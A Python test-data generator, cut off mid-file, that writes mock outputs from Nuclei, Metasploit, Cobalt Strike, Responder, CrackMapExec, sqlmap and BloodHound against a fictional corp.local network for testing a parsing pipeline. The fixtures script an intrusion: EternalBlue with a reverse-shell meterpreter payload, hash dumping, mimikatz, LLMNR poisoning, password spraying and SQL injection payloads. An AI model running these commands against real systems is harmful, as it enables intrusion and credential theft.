#!/usr/bin/env python3
"""Project ASCENSION | Extended Test Data Generator.

This module is responsible for orchestrating the creation of synthetic, high-fidelity
security telemetry and penetration testing output files. By procedurally generating
demonstration logs across a wide array of specialized security tools (e.g., Nuclei,
Metasploit, Cobalt Strike, BloodHound, and OpenVAS), it provides a robust, repeatable
dataset for evaluating the system's ingestion, parsing, and analytical pipelines.

Data Context:
    All generated data artificially targets a localized, standardized subnet to
    maintain referential integrity across the mocked tool outputs. The simulated
    engagement window is strictly constrained between 2024-01-15 and 2024-01-16.

Target Environment Blueprint:
    - 10.0.0.5   : DC01       (Domain Controller)
    - 10.0.0.10  : SQLDB01    (SQL Database Server)
    - 10.0.0.15  : WEBSVR01   (Web Server)
    - 10.0.0.20  : FILESVR01  (File Server)
    - 10.0.0.25  : WS-PC042   (User Workstation)

Usage:
    Execute directly from the command line:
    $ python generate_extended_test_data.py
"""

import json
import os
import sys
import xml.etree.ElementTree as ET
from xml.dom import minidom

# Add project root for imports
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if _ROOT not in sys.path:
    sys.path.insert(0, _ROOT)

# --- TARGET NETWORK ---
TARGETS = {
    "10.0.0.5": {
        "hostname": "DC01",
        "fqdn": "DC01.corp.local",
        "os": "Windows Server 2019",
    },
    "10.0.0.10": {
        "hostname": "SQLDB01",
        "fqdn": "SQLDB01.corp.local",
        "os": "Windows Server 2019",
    },
    "10.0.0.15": {
        "hostname": "WEBSVR01",
        "fqdn": "WEBSVR01.corp.local",
        "os": "Ubuntu 20.04 LTS",
    },
    "10.0.0.20": {
        "hostname": "FILESVR01",
        "fqdn": "FILESVR01.corp.local",
        "os": "Windows Server 2016",
    },
    "10.0.0.25": {
        "hostname": "WS-PC042",
        "fqdn": "WS-PC042.corp.local",
        "os": "Windows 10 Pro",
    },
}

DOMAIN = "CORP.LOCAL"
ENGAGEMENT_BASE = "2024-01-15"


def _prettify_xml(elem: ET.Element) -> bytes:
    """Return a pretty-printed XML string for the Element.

    Args:
        elem (xml.etree.ElementTree.Element): The XML element to format.

    Returns:
        bytes: A formatted XML string.

    Raises:
        Exception: General exception wrapper.
    """
    rough_string = ET.tostring(elem, encoding="unicode")
    reparsed = minidom.parseString(rough_string)
    return reparsed.toprettyxml(indent="  ", encoding="utf-8")


# =============================================================================
# 1. NUCLEI JSONL
# =============================================================================
def generate_nuclei_jsonl() -> str:
    """Generate demo_nuclei.jsonl — Nuclei JSONL output with 8-10 findings.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_nuclei.jsonl' file.

    Returns:
        str: The path to the generated file.
    """
    findings = [
        {
            "template-id": "CVE-2017-0144",
            "info": {
                "name": "EternalBlue SMB Remote Code Execution",
                "severity": "critical",
                "tags": ["cve", "cve2017", "smb", "rce", "eternalblue"],
                "reference": ["https://nvd.nist.gov/vuln/detail/CVE-2017-0144"],
                "description": "MS17-010 EternalBlue SMB RCE allows remote attackers to execute arbitrary code via crafted SMB packets.",
            },
            "type": "network",
            "host": "10.0.0.5:445",
            "matched-at": "10.0.0.5:445",
            "timestamp": "2024-01-15T10:02:14Z",
            "ip": "10.0.0.5",
            "port": "445",
        },
        {
            "template-id": "CVE-2021-44228",
            "info": {
                "name": "Apache Log4j RCE (Log4Shell)",
                "severity": "critical",
                "tags": ["cve", "cve2021", "rce", "log4j", "log4shell", "apache"],
                "reference": ["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"],
                "description": "Apache Log4j2 JNDI features do not protect against attacker-controlled LDAP and other JNDI related endpoints.",
            },
            "type": "http",
            "host": "http://10.0.0.15:8080",
            "matched-at": "http://10.0.0.15:8080/api/login",
            "timestamp": "2024-01-15T10:05:33Z",
            "ip": "10.0.0.15",
            "port": "8080",
        },
        {
            "template-id": "CVE-2020-1938",
            "info": {
                "name": "Apache Tomcat AJP File Read/Inclusion (Ghostcat)",
                "severity": "critical",
                "tags": ["cve", "cve2020", "apache", "tomcat", "ajp", "lfi"],
                "reference": ["https://nvd.nist.gov/vuln/detail/CVE-2020-1938"],
                "description": "Ghostcat vulnerability in Apache Tomcat AJP connector allows reading of webapp files and potential RCE.",
            },
            "type": "network",
            "host": "10.0.0.15:8009",
            "matched-at": "10.0.0.15:8009",
            "timestamp": "2024-01-15T10:07:11Z",
            "ip": "10.0.0.15",
            "port": "8009",
        },
        {
            "template-id": "smb-signing-not-required",
            "info": {
                "name": "SMB Signing Not Required",
                "severity": "high",
                "tags": ["smb", "misconfig", "network"],
                "description": "SMB signing is not required on the remote host, allowing man-in-the-middle and relay attacks.",
            },
            "type": "network",
            "host": "10.0.0.20:445",
            "matched-at": "10.0.0.20:445",
            "timestamp": "2024-01-15T10:10:45Z",
            "ip": "10.0.0.20",
            "port": "445",
        },
        {
            "template-id": "rdp-nla-not-enforced",
            "info": {
                "name": "RDP Network Level Authentication Not Enforced",
                "severity": "high",
                "tags": ["rdp", "misconfig", "windows"],
                "description": "RDP on this host does not enforce Network Level Authentication, exposing it to credential brute-force.",
            },
            "type": "network",
            "host": "10.0.0.5:3389",
            "matched-at": "10.0.0.5:3389",
            "timestamp": "2024-01-15T10:12:28Z",
            "ip": "10.0.0.5",
            "port": "3389",
        },
        {
            "template-id": "git-config-exposure",
            "info": {
                "name": "Git Configuration Exposure",
                "severity": "medium",
                "tags": ["exposure", "git", "devops", "misconfig"],
                "description": "Git configuration file is publicly accessible, potentially leaking repository metadata and credentials.",
            },
            "type": "http",
            "host": "http://10.0.0.15:80",
            "matched-at": "http://10.0.0.15:80/.git/config",
            "timestamp": "2024-01-15T10:15:02Z",
            "ip": "10.0.0.15",
            "port": "80",
        },
        {
            "template-id": "exposed-phpmyadmin",
            "info": {
                "name": "phpMyAdmin Panel Exposed",
                "severity": "medium",
                "tags": ["exposure", "phpmyadmin", "panel"],
                "description": "phpMyAdmin panel is publicly accessible without proper access controls.",
            },
            "type": "http",
            "host": "http://10.0.0.10:80",
            "matched-at": "http://10.0.0.10:80/phpmyadmin/",
            "timestamp": "2024-01-15T10:17:56Z",
            "ip": "10.0.0.10",
            "port": "80",
        },
        {
            "template-id": "directory-listing",
            "info": {
                "name": "Directory Listing Enabled",
                "severity": "low",
                "tags": ["misconfig", "apache", "listing"],
                "description": "Directory listing is enabled on the web server, potentially exposing sensitive files.",
            },
            "type": "http",
            "host": "http://10.0.0.15:80",
            "matched-at": "http://10.0.0.15:80/uploads/",
            "timestamp": "2024-01-15T10:20:34Z",
            "ip": "10.0.0.15",
            "port": "80",
        },
        {
            "template-id": "CVE-2019-0708",
            "info": {
                "name": "BlueKeep RDP Remote Code Execution",
                "severity": "critical",
                "tags": ["cve", "cve2019", "rdp", "rce", "bluekeep", "windows"],
                "reference": ["https://nvd.nist.gov/vuln/detail/CVE-2019-0708"],
                "description": "A remote code execution vulnerability exists in Remote Desktop Services when an unauthenticated attacker connects using RDP.",
            },
            "type": "network",
            "host": "10.0.0.25:3389",
            "matched-at": "10.0.0.25:3389",
            "timestamp": "2024-01-15T10:23:18Z",
            "ip": "10.0.0.25",
            "port": "3389",
        },
        {
            "template-id": "http-missing-security-headers",
            "info": {
                "name": "HTTP Missing Security Headers",
                "severity": "info",
                "tags": ["misconfig", "headers", "generic"],
                "description": "The HTTP response is missing recommended security headers: X-Frame-Options, X-Content-Type-Options, Strict-Transport-Security.",
            },
            "type": "http",
            "host": "http://10.0.0.15:80",
            "matched-at": "http://10.0.0.15:80/",
            "timestamp": "2024-01-15T10:25:41Z",
            "ip": "10.0.0.15",
            "port": "80",
        },
    ]

    filepath = "demo_nuclei.jsonl"
    with open(filepath, "w", encoding="utf-8") as f:
        for finding in findings:
            f.write(json.dumps(finding) + "\n")

    print(f"[+] Generated {filepath} with {len(findings)} findings")
    return filepath


# =============================================================================
# 2. METASPLOIT SPOOL LOG
# =============================================================================
def generate_metasploit_log() -> str:
    """Generate demo_metasploit.log — Metasploit spool log showing MS17-010 exploitation.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_metasploit.log' file.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "[*] Spool started: 2024-01-15 10:30:00 -0500",
        "",
        "msf6 > use exploit/windows/smb/ms17_010_eternalblue",
        "[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp",
        "msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 10.0.0.5",
        "RHOSTS => 10.0.0.5",
        "msf6 exploit(windows/smb/ms17_010_eternalblue) > set RPORT 445",
        "RPORT => 445",
        "msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 10.0.0.100",
        "LHOST => 10.0.0.100",
        "msf6 exploit(windows/smb/ms17_010_eternalblue) > set LPORT 4444",
        "LPORT => 4444",
        "msf6 exploit(windows/smb/ms17_010_eternalblue) > run",
        "",
        "[*] Started reverse TCP handler on 10.0.0.100:4444",
        "[*] 10.0.0.5:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check",
        "[+] 10.0.0.5:445 - Host is likely VULNERABLE to MS17-010! - Windows Server 2019 Standard 17763 x64 (64-bit)",
        "[*] 10.0.0.5:445 - Connecting to target for exploitation.",
        "[+] 10.0.0.5:445 - Connection established for exploitation.",
        "[+] 10.0.0.5:445 - Target OS selected valid for OS indicated by SMB reply",
        "[*] 10.0.0.5:445 - CORE raw buffer dump (53 bytes)",
        "[*] 10.0.0.5:445 - 0x00000000  fc 48 83 e4 f0 e8 c0 00 00 00 41 51 41 50 52 51  .H........AQAPRQ",
        "[+] 10.0.0.5:445 - Sending exploit packet...",
        "[*] 10.0.0.5:445 - Exploit completed, waiting for payload execution...",
        "[*] Sending stage (200774 bytes) to 10.0.0.5",
        "[*] Meterpreter session 1 opened (10.0.0.100:4444 -> 10.0.0.5:49753) at 2024-01-15 10:32:17 -0500",
        "",
        "meterpreter > getuid",
        "Server username: NT AUTHORITY\\SYSTEM",
        "meterpreter > sysinfo",
        "Computer        : DC01",
        "OS              : Windows Server 2019 (10.0 Build 17763).",
        "Architecture    : x64",
        "System Language : en_US",
        "Domain          : CORP",
        "Logged On Users : 6",
        "Meterpreter     : x64/windows",
        "meterpreter > hashdump",
        "Administrator:500:aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b:::",
        "Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::",
        "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:b889e0d47d6fe22c8f0463a717f460dc:::",
        "svc_sql:1103:aad3b435b51404eeaad3b435b51404ee:7c3d2e8ecb34ae88b3f593b1a73fbfe1:::",
        "jsmith:1104:aad3b435b51404eeaad3b435b51404ee:c5a237b7e9d8e708d8436b6148a25fa1:::",
        "meterpreter > ipconfig",
        "",
        "Interface  1",
        "============",
        "Name         : Intel(R) 82574L Gigabit Network Connection",
        "Hardware MAC : 00:0c:29:a1:b2:c3",
        "MTU          : 1500",
        "IPv4 Address : 10.0.0.5",
        "IPv4 Netmask : 255.255.255.0",
        "",
        "meterpreter > run post/windows/gather/credentials/credential_collector",
        "[*] Running module against DC01",
        "[+] Collected 3 sets of credentials",
        "",
        "[*] Spool stopped: 2024-01-15 10:45:00 -0500",
    ]

    filepath = "demo_metasploit.log"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 3. COBALT STRIKE BEACON LOG
# =============================================================================
def generate_cobaltstrike_log() -> str:
    """Generate demo_cobaltstrike.log — Cobalt Strike beacon log.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_cobaltstrike.log' file.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "01/15 10:33:15 UTC [metadata] beacon_id=48291 internal=10.0.0.5 computer=DC01 user=CORP\\admin process=explorer.exe pid=4820 os=Windows Server 2019 barch=x64 is64=1",
        "01/15 10:33:15 UTC [metadata] beacon interval: 60s with 20% jitter",
        "01/15 10:33:20 UTC [input] <analyst1> whoami",
        "01/15 10:33:22 UTC [output] CORP\\admin",
        "01/15 10:33:30 UTC [input] <analyst1> pwd",
        "01/15 10:33:31 UTC [output] C:\\Users\\admin\\Desktop",
        "01/15 10:33:45 UTC [input] <analyst1> net user /domain",
        "01/15 10:33:47 UTC [output]",
        "User accounts for \\\\DC01.CORP.LOCAL",
        "-------------------------------------------------------------------------------",
        "Administrator            Guest                    krbtgt",
        "jsmith                   svc_sql                  svc_backup",
        "helpdesk                 analyst1                 analyst2",
        "The command completed successfully.",
        '01/15 10:34:10 UTC [input] <analyst1> net group "Domain Admins" /domain',
        "01/15 10:34:12 UTC [output]",
        "Group name     Domain Admins",
        "Members",
        "-------------------------------------------------------------------------------",
        "Administrator            admin",
        "The command completed successfully.",
        "01/15 10:35:00 UTC [input] <analyst1> hashdump",
        "01/15 10:35:00 UTC [task] Tasked beacon to dump hashes",
        "01/15 10:35:05 UTC [output]",
        "Administrator:500:aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b:::",
        "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:b889e0d47d6fe22c8f0463a717f460dc:::",
        "jsmith:1104:aad3b435b51404eeaad3b435b51404ee:c5a237b7e9d8e708d8436b6148a25fa1:::",
        "svc_sql:1103:aad3b435b51404eeaad3b435b51404ee:7c3d2e8ecb34ae88b3f593b1a73fbfe1:::",
        "01/15 10:36:00 UTC [input] <analyst1> mimikatz sekurlsa::logonpasswords",
        "01/15 10:36:00 UTC [task] Tasked beacon to run mimikatz sekurlsa::logonpasswords",
        "01/15 10:36:08 UTC [output]",
        "Authentication Id : 0 ; 996 (00000000:000003e4)",
        "Session           : Service from 0",
        "User Name         : svc_sql",
        "Domain            : CORP",
        "Logon Server      : DC01",
        "  * NTLM     : 7c3d2e8ecb34ae88b3f593b1a73fbfe1",
        "  * SHA1     : a4f49c406510bdcab6824ee7c30fd852e32329de",
        "01/15 10:37:30 UTC [input] <analyst1> shell ipconfig /all",
        "01/15 10:37:32 UTC [output]",
        "Windows IP Configuration",
        "   Host Name . . . . . . . . : DC01",
        "   Primary Dns Suffix  . . . : corp.local",
        "   IPv4 Address. . . . . . . : 10.0.0.5",
        "   Subnet Mask . . . . . . . : 255.255.255.0",
        "   Default Gateway . . . . . : 10.0.0.1",
    ]

    filepath = "demo_cobaltstrike.log"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 4. RESPONDER LOG
# =============================================================================
def generate_responder_log() -> str:
    """Generate demo_responder.log — Responder session log with captured hashes.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_responder.log' file.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "                                         __",
        "  .----.-----.-----.-----.-----.-----.--|  |.-----.----.",
        "  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|",
        "  |__| |_____|_____|   __|_____|__|__|_____||_____|__|",
        "                   |__|",
        "",
        "           NBT-NS, LLMNR & MDNS Responder 3.1.3.0",
        "",
        "[+] Listening for events...",
        "[+] Current Session started: 2024-01-15 10:28:00",
        "",
        "[*] [LLMNR]  Poisoned answer sent to 10.0.0.25 for name WPAD",
        "[*] [LLMNR]  Poisoned answer sent to 10.0.0.25 for name SQLDB01",
        "[*] [NBT-NS] Poisoned answer sent to 10.0.0.20 for name FILESVR01",
        "[*] [LLMNR]  Poisoned answer sent to 10.0.0.20 for name WEBSVR01",
        "[*] [NBT-NS] Poisoned answer sent to 10.0.0.25 for name DC01",
        "",
        "[HTTP] NTLMv2 Client   : 10.0.0.25",
        "[HTTP] NTLMv2 Username : CORP\\jsmith",
        "[HTTP] NTLMv2 Hash     : jsmith::CORP:1122334455667788:A1B2C3D4E5F6A7B8C9D0E1F2A3B4C5D6:0101000000000000C0653150DE09D201A1B2C3D4E5F6A7B800000000020008005300310032003300010008004400430030003100040018007300310032003300050018007300310032003300080030003000000000000000000000000000000000",
        "",
        "[SMB] NTLMv2-SSP Client   : 10.0.0.20",
        "[SMB] NTLMv2-SSP Username : CORP\\svc_backup",
        "[SMB] NTLMv2-SSP Hash     : svc_backup::CORP:aabbccddee112233:D1E2F3A4B5C6D7E8F9A0B1C2D3E4F5A6:0101000000000000805A3350DE09D201D1E2F3A4B5C6D7E800000000020008005300310032003300010008004400430030003100040018007300310032003300050018007300310032003300080030003000000000000000000000000000000000",
        "",
        "[SMB] NTLMv2-SSP Client   : 10.0.0.25",
        "[SMB] NTLMv2-SSP Username : CORP\\jsmith",
        "[SMB] NTLMv2-SSP Hash     : jsmith::CORP:5566778899aabb00:F1E2D3C4B5A6F7E8D9C0B1A2E3F4D5C6:0101000000000000402D5550DE09D201F1E2D3C4B5A697E800000000020008005300310032003300010008004400430030003100040018007300310032003300050018007300310032003300080030003000000000000000000000000000000000",
        "",
        "[*] [LLMNR]  Poisoned answer sent to 10.0.0.10 for name WPAD",
        "[HTTP] NTLMv2 Client   : 10.0.0.10",
        "[HTTP] NTLMv2 Username : CORP\\svc_sql",
        "[HTTP] NTLMv2 Hash     : svc_sql::CORP:aabb112233ccddee:B1C2D3E4F5A6B7C8D9E0F1A2B3C4D5E6:01010000000000008036F650DE09D201B1C2D3E4F5A6B7C800000000020008005300310032003300010008004400430030003100040018007300310032003300050018007300310032003300080030003000000000000000000000000000000000",
        "",
        "[*] Skipping previously captured hash for CORP\\jsmith",
        "[+] Exiting...",
    ]

    filepath = "demo_responder.log"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 5. CRACKMAPEXEC LOG
# =============================================================================
def generate_crackmapexec_log() -> str:
    """Generate demo_crackmapexec.log — CrackMapExec output with credential testing.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_crackmapexec.log' file.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "CrackMapExec 5.4.0 - Active Directory Pentest Framework",
        "Engagement: Corp Pentest Q1 2024 | Date: 2024-01-15 11:00:00",
        "",
        "SMB         10.0.0.5    445    DC01             [*] Windows Server 2019 Standard 17763 x64 (name:DC01) (domain:CORP.LOCAL) (signing:True) (SMBv1:False)",
        "SMB         10.0.0.10   445    SQLDB01          [*] Windows Server 2019 Standard 17763 x64 (name:SQLDB01) (domain:CORP.LOCAL) (signing:False) (SMBv1:False)",
        "SMB         10.0.0.15   445    WEBSVR01         [*] Windows Server 2019 Standard 17763 x64 (name:WEBSVR01) (domain:CORP.LOCAL) (signing:False) (SMBv1:False)",
        "SMB         10.0.0.20   445    FILESVR01        [*] Windows Server 2016 Standard 14393 x64 (name:FILESVR01) (domain:CORP.LOCAL) (signing:False) (SMBv1:True)",
        "SMB         10.0.0.25   445    WS-PC042         [*] Windows 10.0 Build 19041 x64 (name:WS-PC042) (domain:CORP.LOCAL) (signing:False) (SMBv1:False)",
        "",
        "SMB         10.0.0.5    445    DC01             [-] CORP.LOCAL\\admin:WrongPassword1 STATUS_LOGON_FAILURE",
        "SMB         10.0.0.5    445    DC01             [-] CORP.LOCAL\\admin:Summer2023! STATUS_LOGON_FAILURE",
        "SMB         10.0.0.5    445    DC01             [+] CORP.LOCAL\\admin:P@ssw0rd2024! (Pwn3d!)",
        "",
        "SMB         10.0.0.10   445    SQLDB01          [+] CORP.LOCAL\\svc_sql:SqlServer2024! (Pwn3d!)",
        "SMB         10.0.0.15   445    WEBSVR01         [+] CORP.LOCAL\\admin:P@ssw0rd2024!",
        "SMB         10.0.0.20   445    FILESVR01        [+] CORP.LOCAL\\admin:P@ssw0rd2024! (Pwn3d!)",
        "SMB         10.0.0.25   445    WS-PC042         [+] CORP.LOCAL\\admin:P@ssw0rd2024! (Pwn3d!)",
        "",
        "SMB         10.0.0.5    445    DC01             [-] CORP.LOCAL\\jsmith:Password123 STATUS_LOGON_FAILURE",
        "SMB         10.0.0.5    445    DC01             [+] CORP.LOCAL\\jsmith:Welcome1!",
        "",
        "SMB         10.0.0.20   445    FILESVR01        [*] Enumerated shares",
        "SMB         10.0.0.20   445    FILESVR01        Share           Permissions     Remark",
        "SMB         10.0.0.20   445    FILESVR01        -----           -----------     ------",
        "SMB         10.0.0.20   445    FILESVR01        ADMIN$          READ,WRITE      Remote Admin",
        "SMB         10.0.0.20   445    FILESVR01        C$              READ,WRITE      Default share",
        "SMB         10.0.0.20   445    FILESVR01        SharedDocs      READ            Company Documents",
        "SMB         10.0.0.20   445    FILESVR01        IT_Backup       READ,WRITE      IT Backup Share",
    ]

    filepath = "demo_crackmapexec.log"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 6. SQLMAP LOG
# =============================================================================
def generate_sqlmap_log() -> str:
    """Generate demo_sqlmap.log — SQLMap output with injection detection and DB enumeration.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_sqlmap.log' file.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "        ___",
        "       __H__",
        " ___ ___[']_____ ___ ___  {1.7.12#stable}",
        "|_ -| . [(]     | .'| . |",
        "|___|_  [.]_|_|_|__,|  _|",
        "      |_|V...       |_|   https://sqlmap.org",
        "",
        "[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal.",
        "",
        "[10:40:15] [INFO] testing connection to the target URL",
        "[10:40:15] [INFO] checking if the target is protected by some kind of WAF/IPS",
        "[10:40:16] [INFO] target URL appears to be unprotected",
        "[10:40:16] [INFO] testing if the target URL content is stable",
        "[10:40:17] [INFO] target URL content is stable",
        "[10:40:17] [INFO] testing if GET parameter 'id' is dynamic",
        "[10:40:17] [INFO] GET parameter 'id' appears to be dynamic",
        "[10:40:18] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')",
        "[10:40:18] [INFO] heuristic (XSS) test shows that GET parameter 'id' might be vulnerable to cross-site scripting (XSS) attacks",
        "[10:40:19] [INFO] testing for SQL injection on GET parameter 'id'",
        "[10:40:19] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'",
        "[10:40:20] [INFO] GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable",
        "[10:40:21] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'",
        "[10:40:22] [INFO] target URL appears to have 4 columns in query",
        "[10:40:22] [INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable",
        "GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N",
        "sqlmap identified the following injection point(s) with a total of 47 HTTP(s) requests:",
        "---",
        "Parameter: id (GET)",
        "    Type: boolean-based blind",
        "    Title: AND boolean-based blind - WHERE or HAVING clause",
        "    Payload: id=1 AND 5732=5732",
        "",
        "    Type: UNION query",
        "    Title: Generic UNION query (NULL) - 4 columns",
        "    Payload: id=-5913 UNION ALL SELECT NULL,CONCAT(0x71766a6b71,0x4d6a42586f,0x71766a6b71),NULL,NULL-- -",
        "---",
        "[10:40:23] [INFO] the back-end DBMS is MySQL",
        "web server operating system: Linux Ubuntu 20.04 (focal)",
        "web application technology: Apache 2.4.41, PHP 7.4.3",
        "back-end DBMS: MySQL >= 5.0 (MariaDB fork)",
        "[10:40:23] [INFO] fetching database names",
        "available databases [4]:",
        "[*] information_schema",
        "[*] mysql",
        "[*] performance_schema",
        "[*] webapp_production",
        "",
        "[10:40:24] [INFO] fetching tables for database: 'webapp_production'",
        "Database: webapp_production",
        "[5 tables]",
        "+------------------+",
        "| Table            |",
        "+------------------+",
        "| customers        |",
        "| orders           |",
        "| payments         |",
        "| sessions         |",
        "| users            |",
        "+------------------+",
        "",
        "[10:40:25] [INFO] fetching columns for table 'users' in database 'webapp_production'",
        "Database: webapp_production",
        "Table: users",
        "[5 columns]",
        "+----------+-------------+",
        "| Column   | Type        |",
        "+----------+-------------+",
        "| id       | int(11)     |",
        "| username | varchar(50) |",
        "| password | varchar(64) |",
        "| email    | varchar(100)|",
        "| role     | varchar(20) |",
        "+----------+-------------+",
        "",
        "[10:40:26] [INFO] fetched data logged to text files under '/tmp/sqlmap/output/10.0.0.15'",
        "[10:40:26] [WARNING] HTTP error codes detected during run:",
        "500 (Internal Server Error) - 3 times",
        "",
        "[*] ending @ 10:40:26 2024-01-15",
    ]

    filepath = "demo_sqlmap.log"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 7. BLOODHOUND JSON
# =============================================================================
def generate_bloodhound_json() -> str:
    """Generate demo_bloodhound.json — BloodHound/SharpHound JSON with users and ACEs.

    Args:
        None: Takes no arguments.

    Raises:
        IOError: If there is an issue writing the 'demo_bloodhound.json' file.
        TypeError: If the static dictionary cannot be JSON serialized.

    Returns:
        str: The path to the generated file.
    """
    data = {
        "data": [
            {
                "Properties": {
                    "name": "ADMINISTRATOR@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": True,
                    "admincount": True,
                    "hasspn": False,
                    "lastlogon": "2024-01-15T09:30:00Z",
                    "pwdlastset": "2023-12-01T08:00:00Z",
                    "description": "Built-in account for administering the computer/domain",
                },
                "Aces": [
                    {
                        "PrincipalSID": "S-1-5-21-3623811015-3361044348-30300820-512",
                        "PrincipalType": "Group",
                        "RightName": "GenericAll",
                        "IsInherited": False,
                    }
                ],
                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-500",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-513",
            },
            {
                "Properties": {
                    "name": "JSMITH@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": True,
                    "admincount": False,
                    "hasspn": False,
                    "lastlogon": "2024-01-15T08:15:00Z",
                    "pwdlastset": "2024-01-02T10:00:00Z",
                    "description": "IT Help Desk - John Smith",
                },
                "Aces": [
                    {
                        "PrincipalSID": "S-1-5-21-3623811015-3361044348-30300820-1104",
                        "PrincipalType": "User",
                        "RightName": "WriteDacl",
                        "IsInherited": False,
                    }
                ],
                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-1104",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-513",
            },
            {
                "Properties": {
                    "name": "SVC_SQL@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": True,
                    "admincount": False,
                    "hasspn": True,
                    "lastlogon": "2024-01-15T10:00:00Z",
                    "pwdlastset": "2023-06-15T12:00:00Z",
                    "description": "SQL Server Service Account",
                    "serviceprincipalnames": ["MSSQLSvc/SQLDB01.corp.local:1433"],
                },
                "Aces": [
                    {
                        "PrincipalSID": "S-1-5-21-3623811015-3361044348-30300820-512",
                        "PrincipalType": "Group",
                        "RightName": "GenericAll",
                        "IsInherited": True,
                    }
                ],
                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-1103",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-513",
            },
            {
                "Properties": {
                    "name": "SVC_BACKUP@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": True,
                    "admincount": False,
                    "hasspn": True,
                    "lastlogon": "2024-01-14T22:00:00Z",
                    "pwdlastset": "2023-03-10T09:00:00Z",
                    "description": "Backup Service Account",
                    "serviceprincipalnames": ["CIFS/FILESVR01.corp.local"],
                },
                "Aces": [],
                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-1105",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-513",
            },
            {
                "Properties": {
                    "name": "HELPDESK@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": True,
                    "admincount": False,
                    "hasspn": False,
                    "lastlogon": "2024-01-15T07:45:00Z",
                    "pwdlastset": "2024-01-10T14:00:00Z",
                    "description": "Help Desk Operator",
                },
                "Aces": [
                    {
                        "PrincipalSID": "S-1-5-21-3623811015-3361044348-30300820-1106",
                        "PrincipalType": "User",
                        "RightName": "ForceChangePassword",
                        "IsInherited": False,
                    }
                ],
                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-1106",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-513",
            },
            {
                "Properties": {
                    "name": "ADMIN@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": True,
                    "admincount": True,
                    "hasspn": False,
                    "lastlogon": "2024-01-15T10:30:00Z",
                    "pwdlastset": "2023-11-20T16:00:00Z",
                    "description": "Domain Admin account - Corp IT",
                },
                "Aces": [
                    {
                        "PrincipalSID": "S-1-5-21-3623811015-3361044348-30300820-512",
                        "PrincipalType": "Group",
                        "RightName": "GenericAll",
                        "IsInherited": False,
                    },
                    {
                        "PrincipalSID": "S-1-5-21-3623811015-3361044348-30300820-1104",
                        "PrincipalType": "User",
                        "RightName": "WriteDacl",
                        "IsInherited": False,
                    },
                ],
                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-1107",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-512",
            },
            {
                "Properties": {
                    "name": "KRBTGT@CORP.LOCAL",
                    "domain": "CORP.LOCAL",
                    "enabled": False,
                    "admincount": True,
                    "hasspn": True,
                    "lastlogon": "1601-01-01T00:00:00Z",
                    "pwdlastset": "2023-01-15T12:00:00Z",
                    "description": "Key Distribution Center Service Account",
                    "serviceprincipalnames": ["kadmin/changepw"],
                },
                "Aces": [],
